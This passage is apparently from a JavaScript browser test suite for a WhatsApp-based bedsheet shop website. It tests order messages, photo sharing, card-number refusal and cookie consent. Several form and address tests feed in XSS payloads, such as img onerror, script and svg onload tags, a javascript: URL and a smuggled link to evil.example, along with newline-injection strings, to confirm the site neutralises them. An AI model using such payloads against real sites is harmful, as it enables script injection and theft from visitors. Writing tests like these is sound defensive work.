      check('the preview shows the photo card that WhatsApp adds from the page address', !!preview && shown(preview) && preview.naturalWidth > 0 && text(card).indexOf(text(doc.querySelector('h1'))) >= 0, preview ? preview.currentSrc : 'no card');
      check('that photo is the one link previews are told to use', !!preview && attr('meta[property="og:image"]', 'content') === SITE + new URL(preview.src).pathname, attr('meta[property="og:image"]', 'content'));
      check('and the page says where the photo comes from', /carries a link to this page/.test(text(bubble)));
    } else {
      check('no photo card is promised before the site has a web address', !card && !/carries a link/.test(text(bubble)));
    }

    // The photo itself, for the chat
    var share = rootNode.querySelector('[data-share]');
    var saved = share ? new URL(share.href) : null;
    check('a second button saves the design\'s photo, a JPEG from this site', !!share && text(share) === 'Save the photo' && share.tagName === 'A' && !share.getAttribute('role') &&
      saved.origin === location.origin && saved.pathname === '/' + product.photo && /\.jpg$/.test(saved.pathname) && (await lookUp(saved.pathname)).ok, share ? share.getAttribute('href') : 'no button');
    equal('the saved photo is named after the design', share ? share.getAttribute('download') : '', slugOf(product) + '.jpg');
    check('a line under it says what to do with the photo', /attach it in our WhatsApp chat/.test(text(rootNode.querySelector('[data-share-note]'))));

    var others = all('main .products .product[data-product]');
    var otherIds = others.map(function (other) { return other.getAttribute('data-product'); });
    check('four more designs are suggested, none of them this one and none twice', others.length === 4 && otherIds.indexOf(product.id) < 0 && otherIds.every(function (id, position) { return otherIds.indexOf(id) === position; }), otherIds.join(', '));
    others.forEach(function (other) { checkCard(other, 'more designs'); });
    check('a link under them leads to the whole shop', all('main .more a').some(function (link) { return new URL(link.href).pathname === '/shop/'; }));
    check('there is no advertisement on a design page', all('.ad-slot').length === 0);
    if (!on.priced) {
      var stray = strayAmounts();
      check('every price on the page is one set in the shop data (none is invented)', stray.length === 0, stray.join(', '));
    }
  };

  /* =====================================================================
     sending the photo with the order, on a phone that can hand a file to another app
     ===================================================================== */

  tests['share-photo'] = async function () {
    var rootNode = doc.querySelector('.pd[data-product]');
    var product = byId(MZ.products, rootNode.getAttribute('data-product'));
    var button = rootNode.querySelector('[data-share]');
    var note = rootNode.querySelector('[data-share-note]');
    var size = null;

    equal('on such a phone the second button offers to send the photo', text(button), 'Send with the photo attached');
    equal('it is announced as a button', button.getAttribute('role'), 'button');
    check('the line under it says to choose WhatsApp and then the shop\'s chat', /Choose WhatsApp, then our chat/.test(text(note)), text(note));
    check('the ordinary order button is still there, and still first', rootNode.querySelector('[data-order]').compareDocumentPosition(button) === Node.DOCUMENT_POSITION_FOLLOWING && isShopLink(rootNode.querySelector('[data-order]').href));

    if (product.sized) {
      size = byId(MZ.sizes, 'double');
      rootNode.querySelector('.chip input[value="double"]').click();
    }
    rootNode.querySelector('[data-step="1"]').click();
    var wanted = orderText(product, size, { quantity: 2 });

    button.click();
    var handed = await until(function () { return log.shared.length === 1; }, 8000);
    if (!check('pressing it hands something to the phone\'s share list', handed, 'nothing was shared')) return;
    var sent = log.shared[0];
    equal('one file is handed over', sent.files.length, 1);
    var file = sent.files[0] || {};
    check('it is the photo of this design: a JPEG, named after the design', file.type === 'image/jpeg' && file.size > 20000 && file.name === slugOf(product) + '.jpg', JSON.stringify(file));
    if (extra === 'share-caption-refused') {
      equal('a phone that will not take words with a photo is given the photo alone', sent.text, null);
    } else {
      equal('the order goes with it as the caption, as chosen on the page', sent.text, wanted);
    }
    equal('the order is copied as well, in case WhatsApp drops the caption', log.copied[log.copied.length - 1], wanted);
    check('the page address is left out: the photo itself is in the chat', (sent.text || '').indexOf('http') < 0 && wanted.indexOf('http') < 0);
    await wait(60);
    equal('afterwards the button says the same as before', text(button), 'Send with the photo attached');
    check('the button is not left looking busy', !button.hasAttribute('aria-busy'));

    button.click();
    await until(function () { return log.shared.length === 2; }, 3000);
    equal('pressing it again sends again', log.shared.length, 2);
    var fetched = performance.getEntriesByType('resource').filter(function (entry) { return entry.initiatorType === 'fetch' && entry.name === location.origin + '/' + product.photo; });
    equal('the photo was fetched once, not once for every press', fetched.length, 1);
    var onDisk = await fetch('/' + product.photo, { cache: 'no-store' }).then(function (response) { return response.blob(); });
    equal('the file handed over is the whole photo (same size as the file on the site)', file.size, onDisk.size);
    check('nothing was opened, and the page stayed where it is', log.opened.length === 0 && log.navigated.length === 0 && !!doc.querySelector('.pd'));
    check('nothing was saved in the browser or handed to analytics', Object.keys(localStorage).length === 0 && doc.cookie === '' && layer().length === 0);
  };

  /* =====================================================================
     the WhatsApp order form
     ===================================================================== */

  function fill(values) {
    $('f-name').value = values.name || '';
    $('f-design').value = values.design || '';
    $('f-size').value = values.size || '';
    $('f-quantity').value = values.quantity === undefined ? '1' : values.quantity;
    $('f-message').value = values.note || '';
  }

  // Presses "Send on WhatsApp" and returns the address the page tried to open (or null).
  function send() {
    var before = log.opened.length;
    var form = $('wa-form');
    if (form.requestSubmit) form.requestSubmit(form.querySelector('button[type="submit"]'));
    else form.dispatchEvent(new Event('submit', { bubbles: true, cancelable: true }));
    return log.opened.length > before ? log.opened[log.opened.length - 1] : null;
  }

  function luhn(digits) {
    var sum = 0;
    var doubled = false;
    for (var i = digits.length - 1; i >= 0; i--) {
      var d = +digits.charAt(i);
      if (doubled) { d *= 2; if (d > 9) d -= 9; }
      sum += d;
      doubled = !doubled;
    }
    return sum % 10 === 0;
  }

  tests.form = async function () {
    var error = $('wa-form-error');
    var rose = byId(MZ.products, 'design-1051');
    var palm = byId(MZ.products, 'design-1047');
    var double = byId(MZ.sizes, 'double');
    var king = byId(MZ.sizes, 'king');
    var oneSize = MZ.products.filter(function (product) { return !product.sized; })[0];   // a design with one size and one price
    var url;

    equal('the name field stops at 60 characters', $('f-name').getAttribute('maxlength'), '60');
    equal('the message field stops at 500 characters', $('f-message').getAttribute('maxlength'), '500');

    // 1. A complete order
    fill({ name: 'Ayesha Khan', design: 'design-1051', size: 'double', quantity: '2', note: 'Please confirm the price.' });
    url = send();
    check('order: WhatsApp is opened once, with the shop\'s number', !!url && isShopLink(url), url);
    equal('order: the message', messageOf(url), orderText(rose, double, { quantity: 2, name: 'Ayesha Khan', note: 'Please confirm the price.', url: pageAddress(rose) }));
    if (MZ.messages.orderIntro === 'Assalam o Alaikum! I would like to order:' && rose.name === 'Purple Rose Stripe' && priced(rose.prices.double)) {
      equal('order: the message, written out in full', messageOf(url),
        'Assalam o Alaikum! I would like to order:\n\nDesign: Purple Rose Stripe\nSize: Double, 230 x 240 cm\nQuantity: 2\n' +
        'Price: ' + (on.priced ? 'Rs. 4,200' : rupees(rose.prices.double)) + ' each\nName: Ayesha Khan\nMessage: Please confirm the price.' +
        (on.live ? '\n\nhttps://www.example.com/shop/purple-rose-stripe-bedsheet-set/' : ''));
    }
    check('order: no error is shown', error.hidden && !text(error));

    // 2. A design that has one size and one price: the size list does not apply to it
    var pick = function (id) { $('f-design').value = id; $('f-design').dispatchEvent(new Event('change', { bubbles: true })); };
    check('the size list can be used to begin with', !$('f-size').disabled);
    pick(oneSize.id);
    check('choosing a design with one size switches the size list off', $('f-size').disabled);
    pick('design-1047');
    check('choosing a printed set switches it on again', !$('f-size').disabled);
    pick(oneSize.id);
    pick('');
    check('and so does going back to "Not sure yet"', !$('f-size').disabled);
    fill({ name: 'Hina', design: oneSize.id, size: 'king', quantity: '3' });
    equal('one-size design: the message says what the item is and its price, and leaves the size out', messageOf(send()), orderText(oneSize, null, { quantity: 3, name: 'Hina', url: pageAddress(oneSize) }));
    if (oneSize.id === 'pc-01' && oneSize.name === 'Lilac Clover' && oneSize.price === 2500 && MZ.messages.orderIntro === 'Assalam o Alaikum! I would like to order:') {
      equal('one-size design: the message, written out in full', messageOf(log.opened[log.opened.length - 1]),
        'Assalam o Alaikum! I would like to order:\n\nDesign: Lilac Clover\nItem: Pure Cotton double bedsheet\nQuantity: 3\nPrice: Rs. 2,500 each\nName: Hina' +
        (on.live ? '\n\nhttps://www.example.com/shop/lilac-clover-pure-cotton-double-bedsheet/' : ''));
    }
    fill({ design: oneSize.id });
    equal('one-size design, one of it: the price is not called "each"', messageOf(send()), orderText(oneSize, null, { quantity: 1, url: pageAddress(oneSize) }));

    // 3. Only part of the form filled in
    fill({ design: 'design-1047' });
    equal('design only: the message', messageOf(send()), orderText(palm, null, { quantity: 1, url: pageAddress(palm) }));
    fill({ size: 'king' });
    equal('size only: the message', messageOf(send()), orderText(null, king, { quantity: 1 }));
    fill({ note: 'Do you have this in blue?' });
    equal('a question only: sent as a question, not an order', messageOf(send()), MZ.messages.general + '\n\nMessage: Do you have this in blue?');
    fill({ name: 'Bilal' });
    equal('a name only: the message', messageOf(send()), MZ.messages.general + '\n\nName: Bilal');
    fill({});
    url = send();
    equal('nothing filled in: a plain greeting is sent', messageOf(url), MZ.messages.general);
    check('nothing filled in: still the shop\'s WhatsApp', isShopLink(url));

    // 3. Quantity is kept between 1 and 99
    [['0', 1], ['-5', 1], ['1000', 99], ['2.7', 2], ['', 1], ['7', 7], ['abc', 1], ['99', 99], ['1e3', 1]].forEach(function (pair) {
      fill({ design: 'design-1047', size: 'king', quantity: pair[0] });
      var sent = messageOf(send());
      check('quantity "' + pair[0] + '" is sent as ' + pair[1], sent.indexOf('\nQuantity: ' + pair[1] + '\n') >= 0 || sent.slice(-('\nQuantity: ' + pair[1]).length) === '\nQuantity: ' + pair[1], sent);
      equal('quantity "' + pair[0] + '": the field is corrected to ' + pair[1], $('f-quantity').value, String(pair[1]));
    });

    // 4. Card numbers are refused
    ['4111 1111 1111 1111', '4111-1111-1111-1111', '5500005555555559', 'my card is 378282246310005 thanks', '6011 0009 9013 9424'].forEach(function (sample) {
      fill({ design: 'design-1047', note: sample });
      url = send();
      check('card number in the message is refused: ' + sample, url === null && !error.hidden && /card number/.test(text(error)) && doc.activeElement === $('f-message'), url);
    });
    fill({ name: '4111 1111 1111 1111' });
    check('card number in the name is refused', send() === null && !error.hidden);
    equal('the warning is announced to screen readers', error.getAttribute('role'), 'alert');

    var harmless = ['Call me on 0311 7464641', '+92 311 7464641', '4111 1111 1111 1112', 'sizes 230 x 240 and 250 x 240', 'order 12345 for 2 sets', '2 Lilac Clover and 1 Navy Medallion, total Rs. 8,300'];
    check('the samples of ordinary numbers really are not card numbers', harmless.every(function (sample) {
      return (sample.match(/\d(?:[ -]?\d){12,18}/g) || []).every(function (run) { return !luhn(run.replace(/\D/g, '')); });
    }));
    harmless.forEach(function (sample) {
      fill({ note: sample });
      url = send();
      check('ordinary numbers are let through: ' + sample, !!url && messageOf(url).indexOf(sample) >= 0 && error.hidden && !text(error), text(error));
    });

    // 5. Text that tries to be code
    var before = doc.body.getElementsByTagName('*').length;
    var hostileName = '<img src=x onerror="window.__xss=1">';
    var hostileNote = '"><script>window.__xss=2</script>\n<svg/onload=window.__xss=3>\njavascript:window.__xss=4 &text=evil&phone=1234567890 %0A%0D #top https://evil.example/?a=b';
    fill({ name: hostileName, design: 'design-1047', size: 'king', note: hostileNote });
    url = send();
    check('hostile text: the link still goes only to the shop\'s WhatsApp', !!url && isShopLink(url), url);
    equal('hostile text: it arrives as plain words, exactly as typed', messageOf(url), orderText(palm, king, { quantity: 1, name: hostileName, note: hostileNote, url: pageAddress(palm) }));
    check('hostile text: the only address added to the message is the design\'s own page', !on.live || messageOf(url).split('\n').pop() === SITE + '/' + palm.path, messageOf(url).split('\n').pop());
    check('hostile text: nothing was added to the page', doc.body.getElementsByTagName('*').length === before && !doc.querySelector('img[src="x"]') && error.hidden);
    await wait(150);
    check('hostile text: nothing ran', window.__xss === undefined);

    // A tampered choice list (someone editing the page in their own browser)
    var fake = doc.createElement('option');
    fake.value = '"><img src=x onerror=window.__xss=5>';
    fake.textContent = 'fake';
    $('f-design').appendChild(fake);
    fill({ design: fake.value, size: 'king' });
    equal('a design that is not in the shop is ignored', messageOf(send()), orderText(null, king, { quantity: 1 }));
    fake.remove();

    // 6. Length limits also hold when the field's own limit is bypassed
    fill({ name: new Array(301).join('A'), note: new Array(2001).join('B') });
    var long = messageOf(send());
    equal('a name is cut to 60 characters', (/Name: (A+)/.exec(long) || [])[1].length, 60);
    equal('a message is cut to 500 characters', (/Message: (B+)/.exec(long) || [])[1].length, 500);

    fill({ name: 'Ali\u0000\u0007\u001b\u007f Khan', note: 'one\t\ttwo   three' });
    var tidy = messageOf(send());
    check('hidden control characters are removed and spacing is tidied', tidy.indexOf('Name: Ali Khan') >= 0 && tidy.indexOf('Message: one two three') >= 0, JSON.stringify(tidy));

    fill({ name: 'Sara\nDesign: 9999 (Free)\r\nSize: King', design: 'design-1047' });
    var lines = messageOf(send()).split('\n');
    check('a name cannot add extra lines to the order',
      lines.filter(function (line) { return /^Design: /.test(line); }).length === 1 && lines.filter(function (line) { return /^Size: /.test(line); }).length === 1 &&
      lines.filter(function (line) { return /^Name: Sara.*9999.*King$/.test(line); }).length === 1, JSON.stringify(lines));

    fill({ note: 'first line\n\n\n\n\nsecond line\r\nthird line' });
    equal('a message keeps its lines, without long gaps', messageOf(send()), MZ.messages.general + '\n\nMessage: first line\n\nsecond line\nthird line');

    var urdu = '\u0645\u062c\u06be\u06d2 \u0688\u0628\u0644 \u0633\u0627\u0626\u0632 \u0686\u0627\u06c1\u06cc\u06d2';
    fill({ name: '\u0639\u0627\u0626\u0634\u06c1', note: urdu + ' \ud83d\ude0a' });
    equal('Urdu writing and emoji arrive unchanged', messageOf(send()), MZ.messages.general + '\n\nName: \u0639\u0627\u0626\u0634\u06c1\nMessage: ' + urdu + ' \ud83d\ude0a');

    // An emoji cut in half by the length limit must not stop the form from working.
    fill({ name: new Array(60).join('A') + '\ud83d\ude0a' });
    url = send();
    check('a symbol cut in half by the length limit does not break the form', !!url && isShopLink(url) && /Name: A{59}$/.test(messageOf(url)), url ? JSON.stringify(messageOf(url).slice(-70)) : 'nothing was opened');

    fill({ name: 'A\ud83d B' });
    url = send();
    check('a broken character in the middle of the text does not break the form either', !!url && isShopLink(url) && /Name: A B$/.test(messageOf(url)), url ? JSON.stringify(messageOf(url).slice(-20)) : 'nothing was opened');

    fill({ name: 'Name', design: 'design-1047', size: 'superking', quantity: '99', note: new Array(501).join('\u0639') });
    url = send();
    info('longestLinkLength', url ? url.length : 0);
    check('the longest possible message still makes a link of reasonable length (under 8,000 characters)', !!url && url.length < 8000, url ? url.length : '');

    equal('WhatsApp was the only thing opened', log.opened.filter(function (address) { return !isShopLink(address); }).length, 0);
    equal('the page never tried to leave for another site', log.navigated.length, 0);
    check('nothing typed was saved in the browser', Object.keys(localStorage).length === 0 && doc.cookie === '');
    check('nothing typed was put in the page address', location.search.indexOf('Ayesha') < 0 && location.hash === '');
  };

  // Some in-app browsers refuse to open a new tab. The form must then open WhatsApp in the same tab.
  tests['form-popup-blocked'] = async function () {
    fill({ name: 'Ayesha Khan', design: 'design-1051', size: 'double', quantity: '1' });
    send();
    await wait(200);
    check('with new tabs blocked, WhatsApp opens in the same tab instead', log.navigated.length === 1 && isShopLink(log.navigated[0]), log.navigated.join(' , '));
    var rose = byId(MZ.products, 'design-1051');
    equal('the message is the same', messageOf(log.navigated[0] || ''), orderText(rose, byId(MZ.sizes, 'double'), { quantity: 1, name: 'Ayesha Khan', url: pageAddress(rose) }));
  };

  /* =====================================================================
     hostile page addresses
     ===================================================================== */

  tests['hostile-address'] = async function () {
    await wait(250);
    var page = doc.documentElement.innerHTML;
    check('nothing from the address is written into the page', page.indexOf('__xss=') < 0 && page.indexOf('onerror=window') < 0);
    check('nothing from the address ran', window.__xss === undefined);
    check('no picture or script was added from the address', !doc.querySelector('img[src="x"], svg[onload], iframe'));
    if ($('wa-form')) {
      equal('the form is not filled in from the address', [$('f-name').value, $('f-design').value, $('f-size').value, $('f-message').value].join('|'), '|||');
      equal('quantity stays at 1', $('f-quantity').value, '1');
    }
    var canonical = attr('link[rel="canonical"]', 'href');
    if (canonical) equal('the canonical address ignores everything after the ?', canonical, (on.live ? SITE : '') + location.pathname);
    else check('an unknown address shows the "not found" page, kept out of search', /noindex/.test(attr('meta[name="robots"]', 'content')) && /not here/.test(text(doc.querySelector('h1'))));
    var wrong = all('a[href*="wa.me"]').filter(function (link) { return !isShopLink(link.href); });
    check('every WhatsApp link is still the shop\'s own', wrong.length === 0, wrong.map(function (link) { return link.href; }).join(' , '));
    check('the address cannot change where the site sends WhatsApp messages', MZ.whatsapp === NUMBER);
  };

  /* =====================================================================
     "not found" page
     ===================================================================== */

  tests['not-found'] = async function () {
    equal('heading', text(doc.querySelector('h1')), 'This page is not here.');
    check('kept out of search engines', /noindex/.test(attr('meta[name="robots"]', 'content')) && !doc.querySelector('link[rel="canonical"]'));
    var links = all('main a').map(function (link) { return new URL(link.href).pathname; });
    equal('offers the shop and the home page', links.join(' '), '/shop/ /');
    check('styles and pictures still load from a deep address', getComputedStyle(doc.body).backgroundColor !== 'rgba(0, 0, 0, 0)' && all('img').filter(shown).every(function (img) { return img.complete && img.naturalWidth > 0; }));
    check('the menu still works from a deep address', all('#site-nav a').every(function (link) { return link.getAttribute('href').charAt(0) === '/' || isShopLink(link.href); }));
  };

  /* =====================================================================
     privacy: nothing optional is set up
     ===================================================================== */

  tests['privacy-off'] = async function () {
    await wait(150);
    check('no privacy bar, because there is nothing to ask about', !doc.querySelector('.consent'));
    expectNothingStarted('nothing switched on');
    check('nothing is saved in the browser', Object.keys(localStorage).length === 0);

    var opener = doc.querySelector('footer [data-privacy-open]');
    check('"Privacy preferences" is in the footer', shown(opener));
    var inText = doc.querySelector('main [data-privacy-open]');
    if (inText) {
      inText.click();
      await frames();
      var opened = doc.querySelector('dialog.prefs');
      check('the "Open privacy preferences" button in the text opens the same panel', !!opened && opened.open);
      if (opened && opened.open) opened.close();
      await frames();
    }
    opener.focus();
    opener.click();
    await frames();
    await settled(1500);
    var dialog = doc.querySelector('dialog.prefs');
    check('it opens a panel', !!dialog && dialog.open && shown(dialog));
    check('the panel is a proper dialog with a title', !!dialog && dialog.matches(':modal') && text($('prefs-title')) === 'Privacy preferences' && dialog.getAttribute('aria-labelledby') === 'prefs-title');
    check('the panel says no analytics or advertising cookies are used', /does not use analytics or advertising cookies at the moment/.test(text(dialog)));
    var essential = $('prefs-essential');
    check('"Essential" is on and cannot be switched off', !!essential && essential.checked && essential.disabled);
    check('no analytics or advertising switches are offered', !$('prefs-analytics') && !$('prefs-ads'));
    check('keyboard focus moves into the panel', !!dialog && dialog.contains(doc.activeElement));
    var close = dialogButton('Close');
    check('there is a Close button', !!close);
    if (close) close.click();
    await frames();
    check('Close removes the panel and returns to the footer link', !doc.querySelector('dialog.prefs') && doc.activeElement === opener);
    check('opening and closing the panel saves nothing', Object.keys(localStorage).length === 0 && doc.cookie === '');
    expectNothingStarted('after closing the panel');
  };

  // A "yes" left in the browser from an earlier time must not start anything when nothing is switched on.
  tests['stale-choice'] = async function () {
    await wait(200);
    check('no privacy bar', !doc.querySelector('.consent'));
    expectNothingStarted('an old "yes" saved in the browser, with nothing switched on');
  };

  /* =====================================================================
     privacy: first visit
     ===================================================================== */

  tests['consent-first'] = async function () {
    await wait(150);
    var bar = doc.querySelector('.consent');
    if (!check('the privacy bar is shown on a first visit', shown(bar))) return;
    check('it is the first thing in the page, so keyboard and screen reader users meet it first', doc.body.firstElementChild === bar);
    equal('it has a name for screen readers', bar.getAttribute('aria-label'), 'Privacy choices');
    var buttons = all('button', bar);
    equal('the three choices', buttons.map(text).join(' | '), 'Accept all | Reject non-essential | Manage preferences');
    var accept = buttons[0];
    var reject = buttons[1];
    var a = getComputedStyle(accept);
    var r = getComputedStyle(reject);
    var different = ['fontSize', 'fontWeight', 'fontFamily', 'color', 'backgroundColor', 'borderTopColor', 'borderTopWidth', 'borderTopStyle', 'paddingTop', 'paddingBottom', 'letterSpacing', 'textTransform', 'opacity']
      .filter(function (key) { return a[key] !== r[key]; });
    check('"Accept all" and "Reject non-essential" look exactly the same', different.length === 0 && accept.className === reject.className, different.join(', '));
    var ab = accept.getBoundingClientRect();
    var rb = reject.getBoundingClientRect();
    check('they are the same height, side by side', Math.abs(ab.height - rb.height) < 1 && Math.abs(ab.top - rb.top) < 1, Math.round(ab.top) + '/' + Math.round(rb.top));
    check('"Reject" is not smaller than "Accept"', rb.width >= ab.width - 1, Math.round(ab.width) + ' vs ' + Math.round(rb.width));
    check('both are big enough to tap (44px)', ab.height >= 44 && rb.height >= 44, Math.round(ab.height));
    check('both can be tapped (nothing lies on top)', onTop(accept) && onTop(reject) && onTop(buttons[2]));
    var words = text(bar);
    check('it says what the cookies are for, and that the site works either way', words.indexOf('We would like to use cookies from Google ' + purposeText() + '.') === 0 && /They stay off unless you agree, and the site works the same either way\./.test(words), words);
    var policy = bar.querySelector('a');
    check('it links to the Cookie Policy', !!policy && new URL(policy.href).pathname === '/cookie-policy/' && (await lookUp('/cookie-policy/')).ok);

    check('nothing is saved before a choice', localStorage.getItem('mz-consent') === null);
    expectNothingStarted('before a choice');

    var space = parseFloat(getComputedStyle(doc.body).paddingBottom);
    check('the page leaves room for the bar, so the bar never hides the end of the page', Math.abs(space - bar.offsetHeight) <= 1, space + ' vs ' + bar.offsetHeight);
    info('barHeight', bar.offsetHeight);
    info('barShareOfScreen', Math.round(bar.offsetHeight / innerHeight * 100) + '%');
    check('the bar takes less than half the screen', bar.offsetHeight < innerHeight * 0.5, bar.offsetHeight + ' of ' + innerHeight);
    var float = doc.querySelector('.float').getBoundingClientRect();
    check('the floating WhatsApp button sits above the bar, not under it', float.bottom <= bar.getBoundingClientRect().top && onTop(doc.querySelector('.float')), Math.round(float.bottom) + ' vs ' + Math.round(bar.getBoundingClientRect().top));
    jump(doc.documentElement.scrollHeight);
    await frames();
    var legal = doc.querySelector('.site-footer__legal').getBoundingClientRect();
    check('at the end of the page the footer links are still above the bar', legal.bottom <= bar.getBoundingClientRect().top + 1, Math.round(legal.bottom) + ' vs ' + Math.round(bar.getBoundingClientRect().top));
    check('the footer\'s "Privacy preferences" can be tapped while the bar is showing', onTop(doc.querySelector('[data-privacy-open]')));
    jump(0);

    // Using the site without answering
    var main = doc.querySelector('main a.btn');
    jump(Math.max(0, main.getBoundingClientRect().top + window.scrollY - 160));
    await frames();
    check('the page can be used without answering', onTop(main));
    jump(0);
    check('using the site does not count as agreeing', localStorage.getItem('mz-consent') === null && googleScripts().length === 0);
  };

  /* =====================================================================
     privacy: making a choice (the way is given in __x)
     ===================================================================== */

  tests['consent-choose'] = async function () {
    await wait(150);
    var want;
    var label = extra;

    if (extra === 'accept') { barButton('Accept all').click(); want = { analytics: true, ads: true }; }
    else if (extra === 'reject') { barButton('Reject non-essential').click(); want = { analytics: false, ads: false }; }
    else {
      barButton('Manage preferences').click();
      await frames();
      await settled(1500);   // the panel lifts into place
      var dialog = doc.querySelector('dialog.prefs');
      if (!check(label + ': "Manage preferences" opens the panel', !!dialog && dialog.open && dialog.matches(':modal'))) return;
      var analyticsBox = $('prefs-analytics');
      var adsBox = $('prefs-ads');
      check(label + ': the panel offers exactly the services that are set up', !!analyticsBox === on.analytics && !!adsBox === on.ads);
      check(label + ': nothing optional is ticked in advance', (!analyticsBox || !analyticsBox.checked) && (!adsBox || !adsBox.checked));
      check(label + ': "Essential" is on and cannot be switched off', $('prefs-essential').checked && $('prefs-essential').disabled);
      check(label + ': each switch has a label and an explanation', all('.prefs__row input', dialog).every(function (input) { return !!nameOf(input) && !!text($(input.getAttribute('aria-describedby'))); }));
      equal(label + ': the buttons', all('.prefs__actions button', dialog).map(text).join(' | '), 'Save my choices | Accept all | Reject non-essential');
      check(label + ': the panel fits on the screen', dialog.getBoundingClientRect().bottom <= innerHeight && dialog.getBoundingClientRect().top >= 0 && dialog.getBoundingClientRect().right <= innerWidth);
      check(label + ': opening the panel has not saved or started anything', localStorage.getItem('mz-consent') === null && googleScripts().length === 0);

      if (extra === 'manage-none') { dialogButton('Save my choices').click(); want = { analytics: false, ads: false }; }
      else if (extra === 'manage-analytics') { analyticsBox.click(); dialogButton('Save my choices').click(); want = { analytics: true, ads: false }; }
      else if (extra === 'manage-ads') { adsBox.click(); dialogButton('Save my choices').click(); want = { analytics: false, ads: true }; }
      else if (extra === 'manage-accept') { dialogButton('Accept all').click(); want = { analytics: true, ads: true }; }
      else if (extra === 'manage-reject') { analyticsBox && analyticsBox.click(); dialogButton('Reject non-essential').click(); want = { analytics: false, ads: false }; }
    }
    await frames();
    await wait(200);
    check(label + ': the panel is closed', !doc.querySelector('dialog.prefs'));
    expectSaved(label, want);
    expectOutcome(label, want);

    // Asking again must not start anything twice.
    doc.querySelector('[data-privacy-open]').click();
    await frames();
    var again = doc.querySelector('dialog.prefs');
    check(label + ': the footer link opens the panel again, showing the choice just made',
      !!again && (!$('prefs-analytics') || $('prefs-analytics').checked === !!(want.analytics && on.analytics)) && (!$('prefs-ads') || $('prefs-ads').checked === !!(want.ads && on.ads)));
    dialogButton('Save my choices').click();
    await frames();
    await wait(150);
    expectOutcome(label + ', saved again unchanged', want);
  };

  /* =====================================================================
     privacy: a choice saved on an earlier visit (given in __seed)
     ===================================================================== */

  tests['consent-saved'] = async function () {
    await wait(200);
    var cases = {
      'accept': { analytics: true, ads: true },
      'reject': { analytics: false, ads: false },
      'analytics': { analytics: true, ads: false },
      'not-boolean': { analytics: false, ads: false },   // a tampered value never counts as a yes
      'expired': null, 'future': null, 'old-version': null, 'broken': null
    };
    var want = cases[seed];
    if (want) {
      expectOutcome('saved choice "' + seed + '"', want);
    } else {
      check('saved choice "' + seed + '" is not trusted: the bar asks again', shown(doc.querySelector('.consent')));
      expectNothingStarted('saved choice "' + seed + '"');
    }
  };

  /* =====================================================================
     privacy: the choice follows the visitor to the next page
     ===================================================================== */

  tests['consent-remembered'] = async function () {
    await wait(150);
    if (out.step === 0) {
      barButton(extra === 'reject' ? 'Reject non-essential' : 'Accept all').click();
      await wait(200);
      allow.failed.push(/googletagmanager\.com|googlesyndication\.com/);
      beforeLeaving();
      var next = new URL('/shop/', location.href);
      next.search = location.search;
      location.assign(next.href);
      return MOVING;
    }
    equal('the next page is the shop', location.pathname, '/shop/');
    expectOutcome('on the next page', extra === 'reject' ? { analytics: false, ads: false } : { analytics: true, ads: true });
  };

  /* =====================================================================
     privacy: changing your mind
     ===================================================================== */

  tests['consent-withdraw'] = async function () {
    await wait(200);
    if (out.step === 0) {
      expectOutcome('before withdrawing', { analytics: true, ads: true });
      // Cookies like the ones Google's code would have set, plus one that has nothing to do with Google.
      ['_ga=GA1.1.111.222', '_ga_TEST000000=GS1.1.1.1', '_gid=GA1.1.3', '_gcl_au=1.1.5', '__gads=ID=1', '__gpi=UID=1', 'keepme=1'].forEach(function (cookie) {
        doc.cookie = cookie + '; path=/; max-age=600';
      });
      out.memo.cookiesBefore = doc.cookie;
      var opener = doc.querySelector('[data-privacy-open]');
      opener.click();
      await frames();
      check('the panel shows what is currently allowed', (!$('prefs-analytics') || $('prefs-analytics').checked) && (!$('prefs-ads') || $('prefs-ads').checked));
      beforeLeaving();
      dialogButton('Reject non-essential').click();   // the page reloads itself here
      return MOVING;
    }
    check('the page started afresh after the choice was withdrawn', out.step === 1);
    expectSaved('after withdrawing', { analytics: false, ads: false });
    expectOutcome('after withdrawing', { analytics: false, ads: false });
    var left = doc.cookie.split(';').map(function (part) { return part.split('=')[0].trim(); }).filter(Boolean);
    check('Google\'s cookies were removed', left.filter(function (name) { return /^(_ga|_gid|_gcl|__gads|__gpi)/.test(name); }).length === 0, left.join(', ') + ' (before: ' + out.memo.cookiesBefore + ')');
    check('a cookie that is not Google\'s was left alone', left.indexOf('keepme') >= 0, left.join(', '));
    doc.cookie = 'keepme=; Max-Age=0; path=/';
  };

  /* =====================================================================
     analytics events
     ===================================================================== */

  function lastEvent(name) {
    var list = eventsNamed(name);
    return list.length ? JSON.stringify(list[list.length - 1]) : '(none)';
  }

  async function doTrackedActions() {
    var done = {};
    var detail = doc.querySelector('.pd[data-product]');
    if (detail) {
      var king = detail.querySelector('.chip input[value="king"]');   // only a design that comes in sizes has size buttons
      if (king) king.click();
      detail.querySelector('[data-step="1"]').click();
      detail.querySelector('[data-order]').click();
      var saver = detail.querySelector('[data-share]');
      if (saver) { saver.addEventListener('click', function (event) { event.preventDefault(); }); saver.click(); }   // saving the photo is not something to count
      done.order = true;
    }
    doc.querySelector('.float').click();
    doc.querySelector('.skip').click();          // a link inside the page: not something to count
    var map = all('a').filter(function (link) { return /google\.com\/maps/.test(link.href); })[0];
    if (map) { map.click(); done.map = true; }
    if ($('wa-form')) {
      fill({ name: 'Zainab Bibi', design: 'design-1050', note: 'My phone is 0300 1234567 and I live near the bazaar' });
      send();
      done.form = true;
    }
    await wait(120);
    return done;
  }

  tests.tracking = async function () {
    await wait(200);
    allow.failed.push(/googletagmanager\.com|googlesyndication\.com/);
    var detail = doc.querySelector('.pd[data-product]');
    var product = detail ? byId(MZ.products, detail.getAttribute('data-product')) : null;

    if (seed !== 'accept' && seed !== 'analytics') {
      // No yes to analytics: whatever the visitor does, nothing may be recorded.
      await doTrackedActions();
      if (seed === 'reject') check('after a "no": no event is recorded', anyEvents().length === 0, JSON.stringify(anyEvents()));
      else check('before any choice: nothing at all is handed to Google', layer().length === 0, JSON.stringify(layer()).slice(0, 300));
      check('no analytics script is asked for', googleScripts().length === 0);

      if (extra === 'then-reject') {
        barButton('Reject non-essential').click();
        await wait(150);
        check('a "no" throws away what was noted while waiting', anyEvents().length === 0, JSON.stringify(anyEvents()));
      }
      if (extra === 'then-accept') {
        barButton('Accept all').click();
        await wait(150);
        var names = layer().map(function (entry) { return Array.isArray(entry) ? entry[0] + (entry[0] === 'event' ? ':' + entry[1] : '') : (entry && entry.event); });
        var config = names.indexOf(on.gtm ? 'gtm.js' : 'config');
        var firstEvent = -1;
